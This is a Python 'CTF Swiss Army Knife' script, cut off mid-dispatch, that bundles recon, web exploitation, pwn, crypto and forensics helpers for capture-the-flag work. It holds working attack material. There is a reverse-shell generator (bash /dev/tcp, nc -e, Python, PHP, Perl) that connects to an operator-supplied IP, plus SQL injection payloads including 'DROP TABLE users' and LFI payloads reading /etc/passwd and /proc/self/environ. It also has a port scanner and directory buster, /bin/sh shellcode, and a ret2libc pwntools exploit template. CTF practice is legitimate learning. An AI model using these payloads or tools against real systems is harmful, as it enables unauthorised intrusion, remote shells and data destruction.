#!/usr/bin/env python3
"""
╔═══════════════════════════════════════════════════════════════╗
║           CTF SWISS ARMY KNIFE - Powered by Python            ║
║   Boot2Root | Web Exploit | RevEng | Crypto | Pwn | Forensics ║
╚═══════════════════════════════════════════════════════════════╝
"""

import os, sys, re, json, base64, hashlib, struct, socket, time
import subprocess, argparse, binascii, string, itertools, math
from urllib.parse import urlparse, urlencode, quote, unquote
from pathlib import Path

# ── Optional imports (graceful fallback) ────────────────────────
def try_import(name, pip_name=None):
    try:
        return __import__(name)
    except ImportError:
        pkg = pip_name or name
        print(f"[!] Missing: {name}  →  pip install {pkg}")
        return None

requests  = try_import("requests")
Crypto    = try_import("Crypto", "pycryptodome")
pwn       = try_import("pwn",    "pwntools")
scapy     = try_import("scapy",  "scapy")

# ══════════════════════════════════════════════════════════════════
#  COLORS & BANNER
# ══════════════════════════════════════════════════════════════════
R="\033[91m"; G="\033[92m"; Y="\033[93m"; B="\033[94m"
M="\033[95m"; C="\033[96m"; W="\033[97m"; X="\033[0m"; BOLD="\033[1m"

def banner():
    print(f"""{M}{BOLD}
  ██████╗████████╗███████╗    ████████╗ ██████╗  ██████╗ ██╗     ██╗  ██╗██╗████████╗
 ██╔════╝╚══██╔══╝██╔════╝    ╚══██╔══╝██╔═══██╗██╔═══██╗██║     ██║ ██╔╝██║╚══██╔══╝
 ██║        ██║   █████╗         ██║   ██║   ██║██║   ██║██║     █████╔╝ ██║   ██║   
 ██║        ██║   ██╔══╝         ██║   ██║   ██║██║   ██║██║     ██╔═██╗ ██║   ██║   
 ╚██████╗   ██║   ██║            ██║   ╚██████╔╝╚██████╔╝███████╗██║  ██╗██║   ██║   
  ╚═════╝   ╚═╝   ╚═╝            ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═╝╚═╝   ╚═╝  
{X}
{C}  [ Boot2Root | Web Exploit | RevEng | Cryptography | Pwn | Forensics ]{X}
{Y}  Author : CTF Toolkit  |  Python 3.8+  |  Usage: python ctf_toolkit.py --help{X}
""")

# ══════════════════════════════════════════════════════════════════
#  UTILITY HELPERS
# ══════════════════════════════════════════════════════════════════
def ok(msg):  print(f"{G}[+]{X} {msg}")
def info(msg):print(f"{C}[*]{X} {msg}")
def warn(msg):print(f"{Y}[!]{X} {msg}")
def err(msg): print(f"{R}[-]{X} {msg}")
def head(msg):print(f"\n{M}{BOLD}{'═'*60}{X}\n{M}{BOLD}  {msg}{X}\n{M}{BOLD}{'═'*60}{X}")

def xor_bytes(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rot(text: str, n: int) -> str:
    result = ""
    for c in text:
        if c.isalpha():
            base = 65 if c.isupper() else 97
            result += chr((ord(c) - base + n) % 26 + base)
        else:
            result += c
    return result

def entropy(data: bytes) -> float:
    if not data: return 0
    freq = [data.count(b)/len(data) for b in set(data)]
    return -sum(p * math.log2(p) for p in freq if p)

# ══════════════════════════════════════════════════════════════════
#  1. BOOT2ROOT (B2R)
# ══════════════════════════════════════════════════════════════════
class Boot2Root:
    """Recon, port scan, service enum, privesc helpers."""

    @staticmethod
    def port_scan(host: str, ports=None, timeout=1.0):
        head(f"PORT SCAN → {host}")
        if ports is None:
            ports = list(range(1, 1025))
        open_ports = []
        for port in ports:
            try:
                with socket.create_connection((host, port), timeout=timeout):
                    ok(f"  {port}/tcp  OPEN")
                    open_ports.append(port)
            except:
                pass
        if not open_ports:
            warn("No open ports found.")
        return open_ports

    @staticmethod
    def banner_grab(host: str, port: int, timeout=3.0):
        head(f"BANNER GRAB → {host}:{port}")
        try:
            s = socket.create_connection((host, port), timeout=timeout)
            s.sendall(b"\r\n")
            banner_data = s.recv(1024)
            s.close()
            ok(f"Banner: {banner_data.decode(errors='replace').strip()}")
            return banner_data
        except Exception as e:
            err(f"Failed: {e}")

    @staticmethod
    def subdomain_enum(domain: str, wordlist_path: str = None):
        head(f"SUBDOMAIN ENUM → {domain}")
        wordlist = ["www","mail","ftp","admin","api","dev","test","stage",
                    "portal","vpn","ns1","ns2","mx","smtp","pop","imap",
                    "shop","blog","m","mobile","app","login","secure"]
        if wordlist_path and Path(wordlist_path).exists():
            with open(wordlist_path) as f:
                wordlist = [l.strip() for l in f if l.strip()]

        found = []
        for sub in wordlist:
            fqdn = f"{sub}.{domain}"
            try:
                ip = socket.gethostbyname(fqdn)
                ok(f"  {fqdn}  →  {ip}")
                found.append((fqdn, ip))
            except:
                pass
        return found

    @staticmethod
    def privesc_checklist():
        head("LINUX PRIVESC CHECKLIST")
        checks = [
            ("sudo -l",                           "Sudo rights"),
            ("cat /etc/passwd",                   "Users"),
            ("cat /etc/crontab",                  "Crontabs"),
            ("find / -perm -4000 2>/dev/null",    "SUID binaries"),
            ("find / -writable -type f 2>/dev/null | grep -v proc", "Writable files"),
            ("env",                               "Environment vars"),
            ("cat /proc/version",                 "Kernel version"),
            ("ss -tlnp",                          "Listening services"),
            ("ls -la /home",                      "Home dirs"),
            ("cat ~/.bash_history 2>/dev/null",   "Bash history"),
        ]
        for cmd, desc in checks:
            print(f"\n{Y}[>] {desc}{X}  ({C}{cmd}{X})")
            try:
                out = subprocess.check_output(cmd, shell=True, stderr=subprocess.DEVNULL, timeout=5)
                print(out.decode(errors="replace")[:500])
            except:
                warn("  (skipped or no output)")

    @staticmethod
    def reverse_shell_gen(ip: str, port: int, shell="bash"):
        head("REVERSE SHELL PAYLOADS")
        payloads = {
            "bash"   : f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
            "nc"     : f"nc -e /bin/sh {ip} {port}",
            "python3": f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));[os.dup2(s.fileno(),i) for i in range(3)];subprocess.call([\"/bin/sh\"])'",
            "php"    : f"php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "perl"   : f"perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
        }
        for name, cmd in payloads.items():
            print(f"\n{G}[ {name} ]{X}\n  {cmd}")
        print(f"\n{Y}[netcat listener]{X}  nc -lvnp {port}")

# ══════════════════════════════════════════════════════════════════
#  2. WEB EXPLOITATION
# ══════════════════════════════════════════════════════════════════
class WebExploit:
    """SQLi, XSS, LFI, directory busting, header analysis."""

    @staticmethod
    def header_analysis(url: str):
        if not requests: return
        head(f"HEADER ANALYSIS → {url}")
        try:
            r = requests.get(url, timeout=10, allow_redirects=True,
                             headers={"User-Agent": "CTF-Toolkit/1.0"})
            ok(f"Status: {r.status_code}")
            for k, v in r.headers.items():
                color = G if k.lower() in ("server","x-powered-by","set-cookie","location") else W
                print(f"  {color}{k}{X}: {v}")
            # flag hunt
            combined = r.text + str(r.headers)
            flags = re.findall(r'[A-Za-z0-9_]{2,10}\{[^}]{3,50}\}', combined)
            if flags:
                ok(f"FLAG CANDIDATE: {flags}")
        except Exception as e:
            err(f"{e}")

    @staticmethod
    def sqli_test(url: str, param: str):
        head(f"SQLI TEST → {url}  param={param}")
        payloads = [
            "' OR '1'='1", "' OR 1=1--", "\" OR \"1\"=\"1",
            "1; DROP TABLE users--", "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--", "' UNION SELECT NULL,NULL,NULL--",
            "1' AND SLEEP(3)--", "1 AND 1=CONVERT(int,@@version)--",
            "' OR 1=1 LIMIT 1--", "') OR ('1'='1",
        ]
        if not requests: return
        base = requests.get(url, timeout=10).text
        for p in payloads:
            try:
                r = requests.get(url, params={param: p}, timeout=10)
                diff = abs(len(r.text) - len(base))
                status = G+"[DIFF]"+X if diff > 50 else " "
                print(f"  {status} payload={repr(p[:40])}  len_diff={diff}")
            except Exception as e:
                err(f"  {e}")

    @staticmethod
    def lfi_test(url: str, param: str):
        head(f"LFI TEST → {url}  param={param}")
        payloads = [
            "../../etc/passwd", "../../../etc/passwd",
            "....//....//etc/passwd", "%2e%2e%2fetc%2fpasswd",
            "/etc/passwd%00", "php://filter/convert.base64-encode/resource=index.php",
            "php://input", "data://text/plain,<?php phpinfo();?>",
            "/proc/self/environ", "/var/log/apache2/access.log",
        ]
        if not requests: return
        for p in payloads:
            try:
                r = requests.get(url, params={param: p}, timeout=10)
                if "root:" in r.text or "<?php" in r.text or "base64" in r.text.lower():
                    ok(f"POSSIBLE LFI! payload={p}")
                    print(r.text[:300])
            except:
                pass

    @staticmethod
    def dir_bust(url: str, wordlist_path: str = None):
        head(f"DIR BUSTER → {url}")
        wordlist = ["admin","login","dashboard","config","backup","api",
                    "uploads","files","images","robots.txt","sitemap.xml",
                    ".git/config","wp-admin","phpmyadmin","secret","flag",
                    "flag.txt","index.php","config.php","db.php","shell.php",
                    ".env","Dockerfile","docker-compose.yml","README.md"]
        if wordlist_path and Path(wordlist_path).exists():
            with open(wordlist_path) as f:
                wordlist = [l.strip() for l in f if l.strip()]
        if not requests: return
        base = url.rstrip("/")
        for word in wordlist:
            try:
                r = requests.get(f"{base}/{word}", timeout=5, allow_redirects=False)
                if r.status_code not in (404, 400, 403):
                    ok(f"  [{r.status_code}]  /{word}")
            except:
                pass

    @staticmethod
    def cookie_decoder(cookie_str: str):
        head("COOKIE DECODER")
        # Try base64
        try:
            dec = base64.b64decode(cookie_str + "==").decode(errors="replace")
            ok(f"Base64 → {dec}")
        except: pass
        # Try URL decode
        ok(f"URL decode → {unquote(cookie_str)}")
        # Try JWT
        if cookie_str.count(".") == 2:
            parts = cookie_str.split(".")
            for i, part in enumerate(parts[:2]):
                try:
                    pad = part + "=="
                    decoded = base64.urlsafe_b64decode(pad).decode()
                    ok(f"JWT part[{i}] → {decoded}")
                except: pass

# ══════════════════════════════════════════════════════════════════
#  3. REVERSE ENGINEERING
# ══════════════════════════════════════════════════════════════════
class ReverseEng:
    """String extraction, disasm helpers, packing/unpacking."""

    @staticmethod
    def extract_strings(filepath: str, min_len=4):
        head(f"EXTRACT STRINGS → {filepath}")
        try:
            with open(filepath, "rb") as f:
                data = f.read()
            pat = rb'[ -~]{' + str(min_len).encode() + rb',}'
            strings = re.findall(pat, data)
            for s in strings:
                decoded = s.decode()
                # highlight interesting
                if any(k in decoded.lower() for k in ["flag","key","pass","secret","admin","token","auth"]):
                    print(f"  {G}★ {decoded}{X}")
                else:
                    print(f"  {decoded}")
            ok(f"Total: {len(strings)} strings")
        except Exception as e:
            err(f"{e}")

    @staticmethod
    def file_info(filepath: str):
        head(f"FILE INFO → {filepath}")
        try:
            with open(filepath, "rb") as f:
                data = f.read()
            # Magic bytes
            magic_map = {
                b"\x7fELF"  : "ELF Binary",
                b"MZ"       : "PE/Windows Executable",
                b"\x89PNG"  : "PNG Image",
                b"PK\x03\x04":"ZIP Archive",
                b"\xff\xd8\xff":"JPEG Image",
                b"GIF8"     : "GIF Image",
                b"%PDF"     : "PDF Document",
                b"OggS"     : "OGG Audio",
                b"fLaC"     : "FLAC Audio",
                b"\x1f\x8b" : "Gzip Compressed",
                b"BZh"      : "Bzip2 Compressed",
                b"7z\xbc\xaf":"7-Zip Archive",
                b"Rar!"     : "RAR Archive",
                b"\x00asm"  : "WebAssembly",
            }
            ftype = "Unknown"
            for magic, name in magic_map.items():
                if data.startswith(magic):
                    ftype = name; break

            ok(f"Type       : {ftype}")
            ok(f"Size       : {len(data)} bytes")
            ok(f"MD5        : {hashlib.md5(data).hexdigest()}")
            ok(f"SHA256     : {hashlib.sha256(data).hexdigest()}")
            ok(f"Entropy    : {entropy(data):.4f}  {'(possibly encrypted/packed)' if entropy(data)>7 else ''}")
            ok(f"Hex header : {data[:16].hex()}")

            # ELF details
            if data[:4] == b"\x7fELF":
                arch = {1:"32-bit",2:"64-bit"}.get(data[4],"?")
                endian = {1:"LE",2:"BE"}.get(data[5],"?")
                ok(f"ELF arch   : {arch} {endian}")
        except Exception as e:
            err(f"{e}")

    @staticmethod
    def disasm_bytes(hex_str: str, arch="x86"):
        head(f"DISASM ({arch}) → {hex_str}")
        try:
            data = bytes.fromhex(hex_str.replace(" ",""))
            # Use capstone if available
            try:
                import capstone
                if arch == "x64":
                    md = capstone.Cs(capstone.CS_ARCH_X86, capstone.CS_MODE_64)
                elif arch == "arm":
                    md = capstone.Cs(capstone.CS_ARCH_ARM, capstone.CS_MODE_ARM)
                else:
                    md = capstone.Cs(capstone.CS_ARCH_X86, capstone.CS_MODE_32)
                for insn in md.disasm(data, 0x1000):
                    print(f"  {insn.address:#010x}  {insn.mnemonic:<8} {insn.op_str}")
            except ImportError:
                warn("capstone not installed (pip install capstone) — showing raw hex")
                for i in range(0, len(data), 16):
                    chunk = data[i:i+16]
                    hex_part = " ".join(f"{b:02x}" for b in chunk)
                    asc_part = "".join(chr(b) if 32<=b<127 else "." for b in chunk)
                    print(f"  {i:04x}:  {hex_part:<48}  {asc_part}")
        except Exception as e:
            err(f"{e}")

    @staticmethod
    def decompile_hint(filepath: str):
        head(f"DECOMPILE HINTS → {filepath}")
        suggestions = [
            ("*.pyc",  "python -m uncompyle6 file.pyc  OR  pycdc file.pyc"),
            ("ELF",    "Ghidra / IDA Free / Binary Ninja / radare2 (r2 -A file)"),
            ("PE",     "x64dbg, Ghidra, or strings -a file.exe"),
            (".jar",   "jadx / jd-gui / cfr-decompiler"),
            (".apk",   "jadx-gui / apktool d app.apk"),
            (".wasm",  "wasm2wat file.wasm  OR  wabt toolkit"),
        ]
        for ext, tool in suggestions:
            print(f"  {Y}{ext:<8}{X}  →  {tool}")

# ══════════════════════════════════════════════════════════════════
#  4. CRYPTOGRAPHY
# ══════════════════════════════════════════════════════════════════
class Crypto:
    """Encoding, classical ciphers, hash tools, RSA helpers."""

    # ── Encoding ────────────────────────────────────────────────
    @staticmethod
    def auto_decode(data: str):
        head("AUTO DECODE")
        raw = data.strip()

        # Base64
        try:
            dec = base64.b64decode(raw + "==").decode()
            ok(f"Base64    → {dec}")
        except: pass

        # Base32
        try:
            dec = base64.b32decode(raw + "=" * ((8 - len(raw)%8)%8)).decode()
            ok(f"Base32    → {dec}")
        except: pass

        # Hex
        try:
            dec = bytes.fromhex(raw.replace(" ","")).decode()
            ok(f"Hex       → {dec}")
        except: pass

        # URL decode
        ok(f"URL       → {unquote(raw)}")

        # Binary
        try:
            bits = raw.replace(" ","")
            if all(c in "01" for c in bits) and len(bits)%8==0:
                dec = "".join(chr(int(bits[i:i+8],2)) for i in range(0,len(bits),8))
                ok(f"Binary    → {dec}")
        except: pass

        # ROT13
        ok(f"ROT13     → {rot(raw,13)}")

        # Caesar brute
        for n in range(1,26):
            attempt = rot(raw, n)
            if any(w in attempt.lower() for w in ["the","flag","ctf","and","you"]):
                ok(f"Caesar+{n:<2}  → {attempt}")

    @staticmethod
    def hash_identify(h: str):
        head(f"HASH IDENTIFY → {h}")
        rules = [
            (32,  "MD5"),
            (40,  "SHA-1"),
            (56,  "SHA-224"),
            (64,  "SHA-256"),
            (96,  "SHA-384"),
            (128, "SHA-512"),
        ]
        hl = len(h)
        for length, name in rules:
            if hl == length and all(c in string.hexdigits for c in h):
                ok(f"Likely {name} (length={hl})")
                return name
        if h.startswith("$2"):  ok("Likely bcrypt")
        elif h.startswith("$1"): ok("Likely MD5-crypt")
        else: warn(f"Unknown hash format (length={hl})")

    @staticmethod
    def hash_data(data: str):
        head(f"HASH → {data[:40]}")
        d = data.encode()
        for algo in ("md5","sha1","sha224","sha256","sha384","sha512"):
            h = hashlib.new(algo, d).hexdigest()
            print(f"  {Y}{algo:<8}{X}  {h}")

    # ── RSA helpers ─────────────────────────────────────────────
    @staticmethod
    def rsa_small_e(n: int, e: int, c: int):
        head("RSA SMALL-e ATTACK (e=3, no padding)")
        # cube root
        import gmpy2
        m, exact = gmpy2.iroot(c, e)
        if exact:
            ok(f"m (int)  = {m}")
            try:
                ok(f"m (str)  = {m.to_bytes((m.bit_length()+7)//8,'big').decode()}")
            except: pass
        else:
            warn("Exact root not found. Try Coppersmith or add more ciphertexts (Håstad).")

    @staticmethod
    def rsa_factor_small(n: int):
        head(f"RSA FACTOR (small n={n})")
        if n < 2:
            err("n too small"); return
        for p in range(2, min(int(n**0.5)+2, 10_000_000)):
            if n % p == 0:
                q = n // p
                ok(f"p = {p}, q = {q}")
                phi = (p-1)*(q-1)
                ok(f"φ(n) = {phi}")
                return p, q
        warn("Could not factor (n too large for trial division). Try factordb.com")

    @staticmethod
    def vigenere_crack(ct: str, key: str = None):
        head("VIGENÈRE")
        ct = ct.upper()
        if key:
            pt = ""
            for i, c in enumerate(ct):
                if c.isalpha():
                    pt += chr((ord(c) - ord(key[i%len(key)].upper()) % 26) + 65)
                else:
                    pt += c
            ok(f"Decrypted → {pt}")
        else:
            warn("Key not provided. Try Index of Coincidence analysis or dcode.fr")

    @staticmethod
    def xor_crack(hex_ct: str, key_len: int = 1):
        head(f"XOR CRACK (key_len={key_len})")
        ct = bytes.fromhex(hex_ct.replace(" ",""))
        if key_len == 1:
            best_score, best_key, best_pt = 0, 0, b""
            for k in range(256):
                pt = xor_bytes(ct, bytes([k]))
                score = sum(1 for b in pt if chr(b).lower() in "etaoin shrdlu")
                if score > best_score:
                    best_score, best_key, best_pt = score, k, pt
            ok(f"Best key = 0x{best_key:02x} ({best_key})")
            ok(f"Plaintext → {best_pt.decode(errors='replace')}")
        else:
            warn(f"Multi-byte XOR: split ciphertext into {key_len} streams and crack each as single-byte XOR.")

# ══════════════════════════════════════════════════════════════════
#  5. PWN / BINARY EXPLOITATION
# ══════════════════════════════════════════════════════════════════
class Pwn:
    """Buffer overflow helpers, shellcode, format string, ROP."""

    @staticmethod
    def cyclic(length: int = 100):
        head(f"CYCLIC PATTERN (len={length})")
        # De Bruijn sequence
        def debruijn(alphabet, n):
            a = [0]*len(alphabet)*n
            seq = []
            def db(t, p):
                if t > n:
                    if n % p == 0:
                        seq.extend(a[1:p+1])
                else:
                    a[t] = a[t-p]
                    db(t+1,p)
                    for j in range(a[t-p]+1, len(alphabet)):
                        a[t]=j
                        db(t+1,t)
            db(1,1)
            return "".join(alphabet[i] for i in seq)
        pattern = debruijn(string.ascii_lowercase, 4)[:length]
        ok(f"Pattern:\n{pattern}")
        return pattern

    @staticmethod
    def cyclic_find(value, pattern_len=200):
        head(f"CYCLIC FIND → {value!r}")
        def debruijn(alphabet, n):
            a = [0]*len(alphabet)*n; seq=[]
            def db(t,p):
                if t>n:
                    if n%p==0: seq.extend(a[1:p+1])
                else:
                    a[t]=a[t-p]; db(t+1,p)
                    for j in range(a[t-p]+1,len(alphabet)):
                        a[t]=j; db(t+1,t)
            db(1,1)
            return "".join(alphabet[i] for i in seq)
        pattern = debruijn(string.ascii_lowercase, 4)
        if isinstance(value, int):
            try:
                val_bytes = struct.pack("<I", value)
                substr = val_bytes.decode("latin-1")
            except:
                val_bytes = struct.pack("<Q", value)
                substr = val_bytes.decode("latin-1")
        else:
            substr = value
        idx = pattern.find(substr)
        if idx == -1:
            warn("Not found in pattern.")
        else:
            ok(f"Offset = {idx}")
        return idx

    @staticmethod
    def shellcode_x86():
        head("SHELLCODE x86 (Linux /bin/sh)")
        sc = (
            b"\x31\xc0"             # xor eax, eax
            b"\x50"                 # push eax
            b"\x68\x2f\x2f\x73\x68"# push "//sh"
            b"\x68\x2f\x62\x69\x6e"# push "/bin"
            b"\x89\xe3"             # mov ebx, esp
            b"\x50"                 # push eax
            b"\x53"                 # push ebx
            b"\x89\xe1"             # mov ecx, esp
            b"\xb0\x0b"            # mov al, 11
            b"\xcd\x80"            # int 0x80
        )
        escaped = "".join("\\x{:02x}".format(b) for b in sc)
        ok(f"Length  : {len(sc)} bytes")
        ok(f"Hex     : {sc.hex()}")
        ok(f"Escaped : {escaped}")
        return sc

    @staticmethod
    def format_string_test(url_or_host, port=None, param=None):
        head("FORMAT STRING PAYLOADS")
        payloads = ["%p "*8, "%s "*4, "%x "*8, "%n", "%hn",
                    "AAAA%p%p%p%p", "AAAA%08x.%08x",
                    "%1$p %2$p %3$p", "%7$s"]
        for p in payloads:
            print(f"  {Y}{repr(p)}{X}")
        info("Send each payload; look for memory addresses (0x...) or crashes.")

    @staticmethod
    def ret2libc_template(binary: str = "./vuln", ip: str = "localhost", port: int = 4444):
        head("RET2LIBC / PWNTOOLS TEMPLATE")
        template = f'''#!/usr/bin/env python3
from pwn import *

# ── config ───────────────────────────────────────────────────────
elf  = ELF("{binary}")
libc = ELF("./libc.so.6")          # adjust path
context.binary = elf
context.log_level = "debug"

# ── connect ──────────────────────────────────────────────────────
# p = process(elf.path)
p = remote("{ip}", {port})

# ── stage 1: leak libc base ──────────────────────────────────────
OFFSET  = 72                         # find with cyclic()
pop_rdi = 0xdeadbeef                 # ROPgadget --binary vuln | grep "pop rdi"
ret_gad = 0xdeadbeef                 # for stack alignment

puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
main     = elf.sym["main"]

payload  = b"A" * OFFSET
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(main)

p.sendlineafter(b":", payload)
leak = u64(p.recvline().strip().ljust(8, b"\\x00"))
log.success(f"puts @ {{leak:#x}}")

libc.address = leak - libc.sym["puts"]
log.success(f"libc @ {{libc.address:#x}}")

# ── stage 2: /bin/sh ─────────────────────────────────────────────
bin_sh  = next(libc.search(b"/bin/sh"))
system  = libc.sym["system"]

payload2  = b"A" * OFFSET
payload2 += p64(ret_gad)             # alignment
payload2 += p64(pop_rdi)
payload2 += p64(bin_sh)
payload2 += p64(system)

p.sendlineafter(b":", payload2)
p.interactive()
'''
        print(template)
        # also write to file
        Path("/tmp/exploit.py").write_text(template)
        ok("Saved to /tmp/exploit.py")

# ══════════════════════════════════════════════════════════════════
#  6. DIGITAL FORENSICS
# ══════════════════════════════════════════════════════════════════
class Forensics:
    """Steganography hints, metadata, PCAP, carving, hex dump."""

    @staticmethod
    def hex_dump(filepath: str, limit=512):
        head(f"HEX DUMP → {filepath}")
        try:
            with open(filepath,"rb") as f:
                data = f.read(limit)
            for i in range(0, len(data), 16):
                chunk = data[i:i+16]
                hex_p = " ".join(f"{b:02x}" for b in chunk)
                asc_p = "".join(chr(b) if 32<=b<127 else "." for b in chunk)
                print(f"  {i:08x}  {hex_p:<48}  {asc_p}")
        except Exception as e:
            err(f"{e}")

    @staticmethod
    def steg_hints(filepath: str):
        head(f"STEGANOGRAPHY HINTS → {filepath}")
        ext = Path(filepath).suffix.lower()
        hints = {
            ".png" : ["zsteg file.png","steghide extract -sf file.png","pngcheck file.png","binwalk -e file.png","stegsolve.jar"],
            ".jpg" : ["steghide extract -sf file.jpg","stegseek file.jpg wordlist.txt","exiftool file.jpg","strings file.jpg | grep flag"],
            ".bmp" : ["stegsolve.jar → bit-plane viewer","zsteg file.bmp"],
            ".wav" : ["sonic-visualiser (spectrogram view)","steghide extract -sf file.wav","audacity (look for morse/spectral)"],
            ".mp3" : ["mp3stego","id3v2 -l file.mp3"],
            ".pdf" : ["pdftotext file.pdf","strings file.pdf | grep flag","binwalk -e file.pdf"],
        }
        tools = hints.get(ext, ["binwalk -e file","strings file | grep flag","file file","exiftool file"])
        for t in tools:
            print(f"  {G}${X} {t.replace('file', filepath)}")

        # Run exiftool if available
        try:
            out = subprocess.check_output(["exiftool", filepath], stderr=subprocess.DEVNULL, timeout=5)
            info("EXIF DATA:")
            print(out.decode(errors="replace")[:600])
        except:
            pass

    @staticmethod
    def carve_file(filepath: str):
        head(f"FILE CARVING → {filepath}")
        signatures = {
            b"\x89PNG\r\n\x1a\n" : "PNG",
            b"\xff\xd8\xff"       : "JPEG",
            b"PK\x03\x04"         : "ZIP",
            b"\x1f\x8b\x08"       : "GZIP",
            b"GIF89a"             : "GIF",
            b"GIF87a"             : "GIF",
            b"%PDF"               : "PDF",
            b"\x7fELF"            : "ELF",
            b"MZ"                 : "PE",
            b"Rar!"               : "RAR",
            b"7z\xbc\xaf\x27\x1c": "7ZIP",
            b"fLaC"               : "FLAC",
            b"OggS"               : "OGG",
        }
        try:
            with open(filepath,"rb") as f:
                data = f.read()
            found = []
            for sig, name in signatures.items():
                off = 0
                while True:
                    idx = data.find(sig, off)
                    if idx == -1: break
                    ok(f"Found {name} at offset 0x{idx:x} ({idx})")
                    found.append((idx, name, sig))
                    off = idx + 1
            if not found:
                warn("No known file signatures found.")
            else:
                info("Use 'dd if=file bs=1 skip=OFFSET of=carved.ext' to extract.")
        except Exception as e:
            err(f"{e}")

    @staticmethod
    def pcap_extract_strings(filepath: str):
        head(f"PCAP STRING HUNT → {filepath}")
        try:
            with open(filepath,"rb") as f:
                data = f.read()
            strings_found = re.findall(rb'[ -~]{6,}', data)
            interesting = []
            for s in strings_found:
                sd = s.decode(errors="replace")
                if any(k in sd.lower() for k in ["flag","ctf","pass","token","key","secret","GET","POST","HTTP"]):
                    interesting.append(sd)
            for s in interesting:
                print(f"  {G}>{X} {s}")
            ok(f"Found {len(interesting)} interesting strings (of {len(strings_found)} total)")
            info("For full PCAP analysis: tshark -r file.pcap -T fields -e http.request.uri")
        except Exception as e:
            err(f"{e}")

    @staticmethod
    def find_flags(filepath: str, pattern: str = r'[A-Za-z0-9_]{2,10}\{[^}]{3,50}\}'):
        head(f"FLAG HUNT → {filepath}")
        try:
            with open(filepath,"rb") as f:
                data = f.read()
            text = data.decode(errors="replace")
            flags = re.findall(pattern, text)
            if flags:
                for flag in set(flags):
                    ok(f"FLAG: {flag}")
            else:
                warn("No flags matched pattern. Try --pattern to customize.")
        except Exception as e:
            err(f"{e}")

# ══════════════════════════════════════════════════════════════════
#  CLI ENTRY POINT
# ══════════════════════════════════════════════════════════════════
def main():
    banner()
    p = argparse.ArgumentParser(
        description="CTF Swiss Army Knife",
        formatter_class=argparse.RawTextHelpFormatter
    )
    sub = p.add_subparsers(dest="module", help="Module to run")

    # ── B2R ──────────────────────────────────────────────────────
    b2r = sub.add_parser("b2r", help="Boot2Root tools")
    b2r.add_argument("action", choices=["scan","banner","subdomain","privesc","revshell"])
    b2r.add_argument("--host");  b2r.add_argument("--port", type=int, default=80)
    b2r.add_argument("--domain"); b2r.add_argument("--ip")
    b2r.add_argument("--wordlist")

    # ── Web ──────────────────────────────────────────────────────
    web = sub.add_parser("web", help="Web exploitation")
    web.add_argument("action", choices=["headers","sqli","lfi","dirbust","cookie"])
    web.add_argument("--url"); web.add_argument("--param", default="id")
    web.add_argument("--wordlist"); web.add_argument("--cookie")

    # ── RevEng ───────────────────────────────────────────────────
    rev = sub.add_parser("rev", help="Reverse engineering")
    rev.add_argument("action", choices=["strings","info","disasm","hints"])
    rev.add_argument("--file"); rev.add_argument("--hex")
    rev.add_argument("--arch", default="x86"); rev.add_argument("--minlen", type=int, default=4)

    # ── Crypto ───────────────────────────────────────────────────
    cry = sub.add_parser("crypto", help="Cryptography")
    cry.add_argument("action", choices=["decode","hashid","hash","xor","rsa_factor","vigenere"])
    cry.add_argument("--data"); cry.add_argument("--keylen", type=int, default=1)
    cry.add_argument("--n", type=int); cry.add_argument("--e", type=int, default=65537)
    cry.add_argument("--c", type=int); cry.add_argument("--key")

    # ── Pwn ──────────────────────────────────────────────────────
    pwn_p = sub.add_parser("pwn", help="Binary exploitation")
    pwn_p.add_argument("action", choices=["cyclic","find","shellcode","fmtstr","template"])
    pwn_p.add_argument("--length", type=int, default=100)
    pwn_p.add_argument("--value"); pwn_p.add_argument("--binary", default="./vuln")
    pwn_p.add_argument("--ip", default="localhost"); pwn_p.add_argument("--port", type=int, default=4444)

    # ── Forensics ────────────────────────────────────────────────
    for_p = sub.add_parser("forensics", help="Digital forensics")
    for_p.add_argument("action", choices=["hexdump","steg","carve","pcap","flag"])
    for_p.add_argument("--file"); for_p.add_argument("--pattern")

    args = p.parse_args()

    if not args.module:
        p.print_help()
        print(f"""
{Y}QUICK EXAMPLES:{X}
  python ctf_toolkit.py b2r scan --host 10.10.10.10
  python ctf_toolkit.py b2r revshell --ip 10.0.0.1 --port 4444
  python ctf_toolkit.py web headers --url http://target.com
  python ctf_toolkit.py web sqli --url http://target.com/login --param username
  python ctf_toolkit.py web dirbust --url http://target.com
  python ctf_toolkit.py rev info --file ./challenge
  python ctf_toolkit.py rev strings --file ./challenge --minlen 6
  python ctf_toolkit.py rev disasm --hex "31c050682f2f7368" --arch x86
  python ctf_toolkit.py crypto decode --data "SGVsbG8gV29ybGQ="
  python ctf_toolkit.py crypto xor --data "deadbeef1234" --keylen 1
  python ctf_toolkit.py crypto rsa_factor --n 3233
  python ctf_toolkit.py pwn cyclic --length 150
  python ctf_toolkit.py pwn shellcode
  python ctf_toolkit.py pwn template --binary ./vuln --ip 10.10.10.10 --port 1337
  python ctf_toolkit.py forensics flag --file ./dump.bin
  python ctf_toolkit.py forensics steg --file ./image.png
  python ctf_toolkit.py forensics carve --file ./mystery.bin
""")
        return

    # ── Dispatch ─────────────────────────────────────────────────
    if args.module == "b2r":
        b = Boot2Root()
        if args.action == "scan":
            b.port_scan(args.host)
        elif args.action == "banner":
            b.banner_grab(args.host, args.port)
        elif args.action == "subdomain":
            b.subdomain_enum(args.domain, args.wordlist)
        elif args.action == "privesc":
            b.privesc_checklist()
        elif args.action == "revshell":
            b.reverse_shell_gen(args.ip, args.port)

    elif args.module == "web":
        w = WebExploit()
        if args.action == "headers":
            w.header_analysis(args.url)
        elif args.action == "sqli":
            w.sqli_test(args.url, args.param)
        elif args.action == "lfi":
            w.lfi_test(args.url, args.param)
        elif args.action == "dirbust":
            w.dir_bust(args.url, args.wordlist)
        elif args.action == "cookie":
            w.cookie_decoder(args.cookie)

    elif args.module == "rev":
